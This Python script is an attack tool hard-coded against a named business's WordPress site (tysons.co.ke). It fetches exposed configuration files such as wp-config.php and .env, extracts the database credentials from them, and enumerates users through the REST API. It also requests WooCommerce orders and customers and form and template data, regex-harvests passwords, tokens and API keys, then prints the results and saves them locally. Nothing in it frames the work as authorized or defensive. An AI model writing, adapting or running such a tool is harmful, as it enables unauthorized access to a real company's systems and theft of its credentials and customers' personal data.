#!/usr/bin/env python3
"""
Tysons Limited - Complete Data Extraction Suite
Combines all extraction methods into one script
"""

import requests
import json
import re
import time
import hashlib
import base64
from urllib.parse import urljoin
from concurrent.futures import ThreadPoolExecutor

class UltimateDataExtractor:
    def __init__(self, base_url):
        self.base_url = base_url
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
        self.extracted_data = {
            'configs': {},
            'users': [],
            'database': {},
            'media': [],
            'forms': [],
            'templates': [],
            'woocommerce': [],
            'credentials': {}
        }
        
    def run_full_extraction(self):
        """Run all extraction methods"""
        
        print("="*60)
        print("🎯 Tysons Limited - Complete Data Extraction")
        print("="*60)
        
        # Phase 1: Config Extraction
        print("\n[+] Phase 1: Extracting Configuration Files")
        self.extract_all_configs()
        
        # Phase 2: User Extraction
        print("\n[+] Phase 2: Extracting User Data")
        self.extract_user_data()
        
        # Phase 3: Database Extraction
        print("\n[+] Phase 3: Extracting Database Data")
        self.extract_database_data()
        
        # Phase 4: Media Extraction
        print("\n[+] Phase 4: Extracting Media Files")
        self.extract_media_files()
        
        # Phase 5: Form Extraction
        print("\n[+] Phase 5: Extracting Form Data")
        self.extract_form_data()
        
        # Phase 6: Template Extraction
        print("\n[+] Phase 6: Extracting Template Data")
        self.extract_template_data()
        
        # Phase 7: WooCommerce Extraction
        print("\n[+] Phase 7: Extracting WooCommerce Data")
        self.extract_woocommerce_data()
        
        # Phase 8: Credential Extraction
        print("\n[+] Phase 8: Extracting Credentials")
        self.extract_credentials()
        
        # Generate Report
        self.generate_report()
        
        return self.extracted_data
    
    def extract_all_configs(self):
        """Extract all configuration files"""
        config_files = [
            'wp-config.php', '.env', 'config.json', 'settings.ini',
            'wp-content/themes/listivo/config.json',
            'wp-content/plugins/listivo-core/config.php',
            'wp-content/plugins/contact-form-7/includes/config.php',
            'wp-content/plugins/elementor/elementor.php',
        ]
        
        for config_file in config_files:
            url = f"{self.base_url}/{config_file}"
            try:
                response = self.session.get(url, timeout=3)
                if response.status_code == 200:
                    self.extracted_data['configs'][config_file] = response.text
                    print(f"    [+] Found: {config_file}")
                    
                    # Extract credentials from configs
                    if 'wp-config.php' in config_file:
                        self.extract_db_credentials(response.text)
            except:
                pass
    
    def extract_db_credentials(self, config_content):
        """Extract database credentials"""
        patterns = {
            'DB_NAME': r"define\(\s*['\"]DB_NAME['\"]\s*,\s*['\"]([^'\"]+)['\"]\s*\);",
            'DB_USER': r"define\(\s*['\"]DB_USER['\"]\s*,\s*['\"]([^'\"]+)['\"]\s*\);",
            'DB_PASSWORD': r"define\(\s*['\"]DB_PASSWORD['\"]\s*,\s*['\"]([^'\"]+)['\"]\s*\);",
            'DB_HOST': r"define\(\s*['\"]DB_HOST['\"]\s*,\s*['\"]([^'\"]+)['\"]\s*\);",
        }
        
        credentials = {}
        for key, pattern in patterns.items():
            match = re.search(pattern, config_content)
            if match:
                credentials[key] = match.group(1)
        
        if credentials:
            self.extracted_data['credentials']['database'] = credentials
            print(f"    [!] DATABASE CREDENTIALS FOUND!")
            for key, value in credentials.items():
                print(f"        {key}: {value}")
    
    def extract_user_data(self):
        """Extract user data"""
        try:
            response = self.session.get(f"{self.base_url}/wp-json/wp/v2/users")
            if response.status_code == 200:
                users = response.json()
                self.extracted_data['users'] = users
                
                for user in users:
                    print(f"    [+] User: {user.get('name', 'Unknown')} (ID: {user.get('id')})")
                    if 'avatar_urls' in user:
                        print(f"        Avatar: {user['avatar_urls'].get('96', 'Unknown')}")
        except:
            pass
    
    def extract_database_data(self):
        """Extract database data"""
        # Try to access various database endpoints
        db_endpoints = [
            f"{self.base_url}/wp-json/wp/v2/posts",
            f"{self.base_url}/wp-json/wp/v2/pages",
            f"{self.base_url}/wp-json/wp/v2/comments",
            f"{self.base_url}/wp-json/wp/v2/categories",
            f"{self.base_url}/wp-json/wp/v2/tags",
            f"{self.base_url}/wp-json/wp/v2/media",
            f"{self.base_url}/wp-json/wp/v2/types",
            f"{self.base_url}/wp-json/wp/v2/statuses",
            f"{self.base_url}/wp-json/wp/v2/taxonomies",
        ]
        
        for endpoint in db_endpoints:
            try:
                response = self.session.get(endpoint, timeout=3)
                if response.status_code == 200:
                    data = response.json()
                    endpoint_name = endpoint.split('/')[-1]
                    self.extracted_data['database'][endpoint_name] = data
                    
                    if isinstance(data, list):
                        print(f"    [+] {endpoint_name}: {len(data)} records")
                    elif isinstance(data, dict):
                        print(f"    [+] {endpoint_name}: {len(data)} items")
            except:
                pass
    
    def extract_media_files(self):
        """Extract media files"""
        try:
            response = self.session.get(f"{self.base_url}/wp-json/wp/v2/media")
            if response.status_code == 200:
                media = response.json()
                self.extracted_data['media'] = media
                print(f"    [+] Media Files: {len(media)}")
                
                for item in media[:5]:  # First 5
                    title = item.get('title', {}).get('rendered', 'Untitled')
                    url = item.get('source_url', 'Unknown')
                    print(f"        - {title}: {url}")
        except:
            pass
    
    def extract_form_data(self):
        """Extract form data"""
        try:
            response = self.session.get(f"{self.base_url}/wp-json/contact-form-7/v1/contact-forms")
            if response.status_code == 200:
                forms = response.json()
                self.extracted_data['forms'] = forms
                print(f"    [+] Contact Forms: {len(forms)}")
                
                for form in forms:
                    print(f"        - {form.get('title', 'Unknown')} (ID: {form.get('id')})")
        except:
            pass
    
    def extract_template_data(self):
        """Extract template data"""
        endpoints = [
            f"{self.base_url}/wp-json/elementor/v1/templates",
            f"{self.base_url}/wp-json/elementor/v1/globals",
            f"{self.base_url}/wp-json/elementor/v1/site-settings",
        ]
        
        for endpoint in endpoints:
            try:
                response = self.session.get(endpoint, timeout=3)
                if response.status_code == 200:
                    data = response.json()
                    self.extracted_data['templates'].append({
                        'endpoint': endpoint,
                        'data': data
                    })
                    print(f"    [+] Elementor data: {endpoint}")
            except:
                pass
    
    def extract_woocommerce_data(self):
        """Extract WooCommerce data"""
        wc_endpoints = [
            f"{self.base_url}/wp-json/wc/v3/orders",
            f"{self.base_url}/wp-json/wc/v3/customers",
            f"{self.base_url}/wp-json/wc/v3/products",
            f"{self.base_url}/wp-json/wc/v3/coupons",
        ]
        
        for endpoint in wc_endpoints:
            try:
                response = self.session.get(endpoint, timeout=3)
                if response.status_code == 200:
                    data = response.json()
                    self.extracted_data['woocommerce'].append({
                        'endpoint': endpoint,
                        'data': data
                    })
                    print(f"    [+] WooCommerce data: {endpoint}")
                    if isinstance(data, list):
                        print(f"        Records: {len(data)}")
            except:
                pass
    
    def extract_credentials(self):
        """Extract credentials from all collected data"""
        
        # Search for credentials in all extracted data
        credential_patterns = [
            (r'[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Z|a-z]{2,}', 'email'),
            (r'password[=:]\s*([^\s\'\"]+)', 'password'),
            (r'api[_-]key[=:]\s*([^\s\'\"]+)', 'api_key'),
            (r'token[=:]\s*([^\s\'\"]+)', 'token'),
            (r'secret[=:]\s*([^\s\'\"]+)', 'secret'),
            (r'auth[=:]\s*([^\s\'\"]+)', 'auth'),
            (r'pwd[=:]\s*([^\s\'\"]+)', 'password'),
            (r'login[=:]\s*([^\s\'\"]+)', 'username'),
            (r'user[=:]\s*([^\s\'\"]+)', 'username'),
        ]
        
        credentials_found = []
        
        # Search in all extracted text data
        for section, data in self.extracted_data.items():
            if isinstance(data, str):
                self.search_text_for_credentials(data, credential_patterns, credentials_found)
            elif isinstance(data, dict):
                self.search_dict_for_credentials(data, credential_patterns, credentials_found)
            elif isinstance(data, list):
                for item in data:
                    if isinstance(item, dict):
                        self.search_dict_for_credentials(item, credential_patterns, credentials_found)
                    elif isinstance(item, str):
                        self.search_text_for_credentials(item, credential_patterns, credentials_found)
        
        if credentials_found:
            self.extracted_data['credentials']['found'] = credentials_found
            print(f"\n    [!] CREDENTIALS FOUND: {len(credentials_found)}")
            for cred in credentials_found[:10]:  # Show first 10
                print(f"        {cred['type']}: {cred['value']}")
    
    def search_text_for_credentials(self, text, patterns, results):
        """Search text for credential patterns"""
        for pattern, type_name in patterns:
            matches = re.finditer(pattern, text, re.IGNORECASE)
            for match in matches:
                results.append({
                    'type': type_name,
                    'value': match.group(1) if match.groups() else match.group(0),
                    'source': text[:100] + '...'
                })
    
    def search_dict_for_credentials(self, data, patterns, results):
        """Search dict for credential patterns"""
        for key, value in data.items():
            if isinstance(value, str):
                for pattern, type_name in patterns:
                    if re.search(pattern, value, re.IGNORECASE):
                        results.append({
                            'type': type_name,
                            'value': value[:100],
                            'source': f"{key}: {value[:50]}..."
                        })
            elif isinstance(value, dict):
                self.search_dict_for_credentials(value, patterns, results)
            elif isinstance(value, list):
                for item in value:
                    if isinstance(item, dict):
                        self.search_dict_for_credentials(item, patterns, results)
    
    def generate_report(self):
        """Generate extraction report"""
        
        print("\n" + "="*60)
        print("📊 DATA EXTRACTION REPORT")
        print("="*60)
        
        print(f"\nTarget: {self.base_url}")
        print(f"Config Files Found: {len(self.extracted_data['configs'])}")
        print(f"Users Found: {len(self.extracted_data['users'])}")
        print(f"Database Records Found: {len(self.extracted_data['database'])}")
        print(f"Media Files Found: {len(self.extracted_data['media'])}")
        print(f"Forms Found: {len(self.extracted_data['forms'])}")
        print(f"Templates Found: {len(self.extracted_data['templates'])}")
        print(f"WooCommerce Records: {len(self.extracted_data['woocommerce'])}")
        
        if 'credentials' in self.extracted_data:
            cred_count = len(self.extracted_data['credentials'].get('found', []))
            print(f"Credentials Found: {cred_count}")
        
        # Save to file
        with open('tysons_extracted_data.json', 'w') as f:
            json.dump(self.extracted_data, f, indent=2)
        print(f"\n[+] Data saved to: tysons_extracted_data.json")
        
        # Create summary
        summary = {
            'timestamp': time.strftime('%Y-%m-%d %H:%M:%S'),
            'target': self.base_url,
            'statistics': {
                'configs': len(self.extracted_data['configs']),
                'users': len(self.extracted_data['users']),
                'database_records': len(self.extracted_data['database']),
                'media_files': len(self.extracted_data['media']),
                'forms': len(self.extracted_data['forms']),
                'templates': len(self.extracted_data['templates']),
                'woocommerce': len(self.extracted_data['woocommerce']),
                'credentials': len(self.extracted_data.get('credentials', {}).get('found', []))
            }
        }
        
        with open('tysons_extraction_summary.json', 'w') as f:
            json.dump(summary, f, indent=2)
        print(f"[+] Summary saved to: tysons_extraction_summary.json")

# Execute full extraction
if __name__ == "__main__":
    extractor = UltimateDataExtractor("https://www.tysons.co.ke/properties")
    extracted_data = extractor.run_full_extraction()
